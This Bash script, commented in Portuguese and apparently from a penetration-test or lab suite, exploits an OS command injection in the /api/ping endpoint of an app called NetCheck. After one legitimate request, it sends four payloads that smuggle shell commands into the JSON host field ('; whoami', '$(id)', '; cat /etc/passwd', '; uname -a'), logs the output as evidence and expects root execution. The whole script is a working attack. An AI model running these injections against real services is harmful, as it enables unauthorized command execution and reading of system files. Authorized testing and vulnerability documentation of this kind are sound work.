#!/usr/bin/env bash
# NET-01: OS command injection no POST /api/ping do NetCheck.
# O campo host entra direto numa string de shell (ping -c 1 -W 2 <host>).
# Metacaractere de shell = comando arbitrario rodando no container.
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"
exige_alvo "$NETCHECK/" "NetCheck"
inicia_evidencia "netcheck_01_cmd_injection.txt"

log "# 1) uso normal: ping no localhost"
req "ping legitimo" \
    -X POST "$NETCHECK/api/ping" \
    -H "Content-Type: application/json" \
    -d '{"host":"127.0.0.1"}'

log ""
log "# 2) injecao com ; whoami  (quem o processo roda)"
req "cmd injection: ; whoami" \
    -X POST "$NETCHECK/api/ping" \
    -H "Content-Type: application/json" \
    -d '{"host":"127.0.0.1; whoami"}'

log ""
log "# 3) injecao com \$(id)  (uid/gid do processo)"
req "cmd injection: \$(id)" \
    -X POST "$NETCHECK/api/ping" \
    -H "Content-Type: application/json" \
    -d '{"host":"$(id)"}'

log ""
log "# 4) leitura de arquivo do container: ; cat /etc/passwd"
req "cmd injection: cat /etc/passwd" \
    -X POST "$NETCHECK/api/ping" \
    -H "Content-Type: application/json" \
    -d '{"host":"127.0.0.1; cat /etc/passwd"}'

log ""
log "# 5) so o comando, sem ping: \$(uname -a)"
req "cmd injection: uname -a" \
    -X POST "$NETCHECK/api/ping" \
    -H "Content-Type: application/json" \
    -d '{"host":"; uname -a"}'

echo
echo ">>> Esperado: whoami=root e id=uid=0 no stdout. Evidencia em $ARQ_EVID"
